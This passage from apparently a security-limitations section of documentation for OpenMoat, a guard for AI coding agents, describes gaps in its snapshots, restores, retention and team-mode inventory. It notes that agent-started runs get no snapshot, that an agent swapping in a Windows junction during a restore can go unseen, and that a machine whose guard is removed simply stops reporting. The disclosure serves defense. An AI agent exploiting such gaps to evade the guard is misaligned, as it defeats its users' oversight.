  file is not read), every path a deny rule names (`.env`, keys, an agent's settings,
  `.moat`), anything inside `.git` (branches, history, the index and hooks are not
  restored: use git for those), nested git repositories, files over 5 MiB, sockets and
  pipes, and names that are not UTF-8. Each snapshot names what it left out
  (`openmoat snapshot --list`), and a restore leaves those paths as they are. An ignored
  file that was there when the snapshot was taken is also left as it is, even when the
  project no longer ignores it.
- **Large projects.** Over 100 000 files or 1 GiB to keep, no snapshot is taken (the
  run says so and goes on); ignore the generated folders.
- **Metadata.** Only contents, symbolic links and the executable bit come back: other
  permissions, owners, times, extended attributes and empty folders do not. Symbolic
  links are not restored on Windows.
- **Runs without one.** A run with `--no-snapshot`, a run started from an agent, an agent
  started without `openmoat run`, and changes made between two snapshots inside one session
  (only the start and the end are kept). A failed snapshot is said and recorded; the run
  goes on.
- **A restore while the agent runs.** Stop the agent first: a file it writes during the
  restore can be overwritten or left half-restored. A path whose folder is a link or a file
  now is skipped and named, never written through. On macOS and Linux this holds even
  when the agent swaps a folder for a link while the restore writes: each write and delete
  is made in the folder that was checked, held open. On Windows each folder is checked
  again right before the change, which leaves a moment in which a junction swapped in is
  not seen.
- **Lost files after the retention.** Per project the newest 50 snapshots are kept, none
  older than 14 days (the newest always). The store holds old contents of the project's
  files on this machine until then; `openmoat uninstall --purge` deletes it.

## Team mode

A team bundle and the inventory ([TEAM.md](TEAM.md), ADR-119) work without a server, and
so without anything that can act on a machine from outside it.

- **Updates wait for a person.** Only `openmoat team update`, from the person's terminal,
  installs a newer bundle: an MDM tool or a script that places one in the folder changes
  nothing until then, and `openmoat inventory --check` reports that it waits. A rule the
  team adds today reaches a machine when its person updates.
- **The signer is trusted as given.** `openmoat team join --signer` trusts the key it is
  handed, for team bundles only. A wrong key, taken from a place the team does not
  control, trusts someone else's bundle; joining prints the signer and the rules it
  brings.
- **A bundle narrows only.** It cannot allow anything or set a setting it does not list;
  a team's allow rules go in a pack each person installs. One team per machine.
- **The inventory is the machine's own report.** A machine whose person removes OpenMoat
  or stops the scheduled job reports nothing; a missing report is the signal. The inventory holds no host name, so a fleet tool matches machines by the
  delivery configuration's `machine:` or by where it collected the file.
- **Versions are what the agents' programs report** on the search path of whoever runs
  the inventory; an agent installed elsewhere, or one whose program cannot be asked,
  reports `unknown`.
